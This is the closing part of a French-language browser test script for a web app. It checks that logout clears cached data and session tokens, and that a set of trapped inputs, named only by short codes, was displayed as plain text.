      await m.evaluate(() => document.querySelector('[data-tab="plus"]').click()); await sleep(400);
      await m.evaluate(() => document.querySelector('[data-act="logout"]').click()); await sleep(400);
      await m.evaluate(() => { const b = document.querySelector('[data-yes]'); if (b) b.click(); });
      await sleep(600);
      const gone = await m.evaluate(() => ({ cache: localStorage.getItem('plantech.m.cache'), ses: localStorage.getItem('plantech.session') || sessionStorage.getItem('plantech.session') }));
      ok(!gone.cache && !gone.ses, `téléphone (${who}) : déconnexion → copie hors connexion et jeton effacés` + (had ? '' : ' (aucune copie n\'existait)'), JSON.stringify({ had, cache: !!gone.cache, ses: !!gone.ses }));
      await m.context().close();
    }
    sse.destroy();

    section('Couverture');
    const expected = ['an', 'co', 'ty', 'st', 'dt', 'br', 'cm', 'mc', 'hn', 'wc', 'tn', 'tc', 'tn2', 'un', 'in', 'ia', 'ic', 'ip', 'ir', 'io', 'in2', 'dn', 'da', 'dc', 'do', 'bk', 'bn', 'mt', 'ma', 'xl', 'lt', 'mt2', 'nl'];
    const miss = expected.filter(t => !allShown.has(t));
    console.log(`  charges piégées affichées comme simple texte quelque part : ${allShown.size} (${[...allShown].sort().join(' ')})`);
    ok(miss.length <= 3, 'les charges piégées ont bien été affichées (le test n\'est pas vide) : ' + (miss.length ? 'non vues : ' + miss.join(', ') : 'toutes vues'), miss.join(', '));
  } finally {
    if (browser) await browser.close();
    S.proc.kill('SIGTERM');
    await sleep(500);
    fs.rmSync(S.tmp, { recursive: true, force: true });
  }
  console.log(`\n${passed + failed} vérifications : ${passed} réussies, ${failed} en échec.`);
  if (probs.length) { console.log('\nProblèmes :'); probs.forEach(x => console.log('  - ' + x)); }
  process.exit(failed ? 1 : 0);
}
main().catch(e => { console.error('ERREUR', e); process.exit(2); });
